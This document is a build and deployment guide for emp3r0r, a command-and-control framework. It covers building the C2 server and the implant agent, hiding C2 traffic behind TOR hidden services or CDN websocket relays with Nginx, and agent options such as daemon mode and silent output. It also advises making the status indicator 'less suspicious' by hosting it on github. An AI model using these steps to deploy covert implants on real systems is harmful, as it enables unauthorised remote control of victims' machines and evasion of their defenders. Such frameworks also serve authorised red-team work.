# how to build

<!-- vim-markdown-toc GFM -->

* [CC (Command and Control)](#cc-command-and-control)
    * [Build CC](#build-cc)
    * [Direct connection](#direct-connection)
    * [TOR](#tor)
    * [CDN](#cdn)
* [Agent (runs on your targets)](#agent-runs-on-your-targets)
    * [CC Indicator](#cc-indicator)
    * [Agent proxy](#agent-proxy)
    * [Auto proxy](#auto-proxy)
    * [DoH server](#doh-server)
    * [Direct connection](#direct-connection-1)
    * [TOR](#tor-1)
    * [CDN](#cdn-1)

<!-- vim-markdown-toc -->

## CC (Command and Control)

This program includes a terminal UI, allowing you to navigate through emp3r0r's features and control your targets (agents)

Currently, emp3r0r supports:

- Direct agent to CC connection using HTTP2
- Connection through TOR via external TOR proxy
- Connection through CDN using websocket, no external program needed

### Build CC

Under `./core`, run `build.py` like this:

```text
❯ ./build.py --target cc
Clean everything and start over? [Y/n] y
CC server address (domain name or ip address): 1.2.3.4
Additional CC server addresses (separate with space): cc.onion cc.yourccserverdomain.com
[!] Generating new certs...
>> creating serial
```

In "additional CC server addresses" prompt, you can add multiple CC server addresses at once

### Direct connection

`1.2.3.4` should be the actual domain/IP address of your CC server, and it has to be reachable for your agents

**If your CC server had more than one names, add them in the prompt, this makes sure the generated cert works for all the names**

To run your CC server: `./emp3r0r`

PS I suggest you have [tmux](https://github.com/jm33-m0/emp3r0r/wiki/Tmux) installed before using the CC program

### TOR

To use TOR, you have to [set up a hidden service](https://community.torproject.org/onion-services/setup/) first

Note: TOR hidden service doesn't need a public IP address to work, you can just run your service from anywhere

Assuming your hidden service is configured as:

```conf
# /etc/tor/torrc
HiddenServiceDir /var/lib/tor/hidden_service/
HiddenServicePort 443 127.0.0.1:8000
```
TOR domain name:

```bash
❯ sudo cat /var/lib/tor/hidden_service/hostname
cc.onion
```

When your hidden service is ready, you can build CC program as mentioned in [Build CC](#build-cc)

To run your CC server: `./emp3r0r`

### CDN

First you need a CDN that can forward websocket traffic for you. FYI, Cloudflare can do that.

I assume you already knew how to configure a CDN for your website. Here we put our CC server behind Nginx:

```text
       HTTP2           websocket in TLS        websocket          websocket                       HTTP2
agent -------> socks5 ------------------> CDN -----------> Nginx ----------> CC websocket server -------> CC
```

Nginx config:

```conf
# NOTE In `http://127.0.0.1:9000/ws`, `/ws` is hard coded in emp3r0r C2
location /emp3r0r {
    proxy_pass http://127.0.0.1:9000/ws;
    proxy_redirect off;
    proxy_http_version 1.1;
    proxy_set_header Upgrade $http_upgrade;
    proxy_set_header Connection "upgrade";
    proxy_set_header Host $http_host;

    # Show realip
    proxy_set_header X-Real-IP $remote_addr;
    proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
}
```

When your CDN and Nginx are ready, you can build CC program as mentioned in [Build CC](#build-cc)

To run CC server with CDN support enabled:

```bash
./cc -cdn2proxy 9000 # 9000 is the listening port of websocket server
```

## Agent (runs on your targets)

### CC Indicator

indicator is important if you use direct connection, emp3r0r agent will keep the CC connection alive if the indicator tells it to,
when indicator tells agent that CC is not online, agent stops CC connection entirely, it turns to poll mode, only sends packets to the indicator

so make your indicator less suspicious, for example, you can put a text file containing `emp3r0r` on github

### Agent proxy

You can specify (hardcode) a proxy address into your agent binary when using `build.py`

If you didn't do that, use `./agent -proxy 'socks5://ip:port'` instead

### Auto proxy

Use UDP broadcasting to communicate and form proxy chain to gain Internet access.

Can be disabled if you don't want the agent to send noisy UDP traffic
 (you can adjust the time interval via `broadcast_interval_min` and `broadcast_interval_max` as well)

### DoH server

Use DNS over HTTPS in agent, to secure our DNS requests, you can opt out if this is not a concern or DoH is unavailable

### Direct connection

Under `./core`, run `build.py` like this:

```text
❯ ./build.py --target agent
CC server address (domain name or ip address): 1.2.3.4
CC status indicator: https://github.com/path/to/your/indicator
[!] Generating new certs...
>> creating serial
...
```

**One agent build can only be run on one target**, otherwise they will conflict

`1.2.3.4` should be the actual domain/IP address of your CC server, and it has to be reachable for your agents

To run agent with direct connection to CC server, just `./agent`, if you want more control:

```
❯ ./agent -h
Usage of ./agent:
  -cdnproxy string
        CDN proxy for emp3r0r agent's C2 communication
  -daemon
        Daemonize
  -doh string
        DNS over HTTPS server for CDN proxy's DNS requests
  -proxy string
        Proxy for emp3r0r agent's C2 communication
  -silent
        Suppress output
```

### TOR

Likewise, build the agent with onion domain name as CC IP

To run agent, you have to run TOR proxy first, I have a [static tor binary](https://github.com/jm33-m0/emp3r0r/tree/master/tor) for you

On your target, run `./agent`, it will automatically use TOR proxy (`socks5://127.0.0.1:9050`)

Or if you want to use a different TOR proxy, type `./agent -proxy 'socks5://addr:port'`

### CDN

Same build proccess, use your domain name as CC IP

```bash
./agent -cdnproxy "wss://example.com/emp3r0r"
```
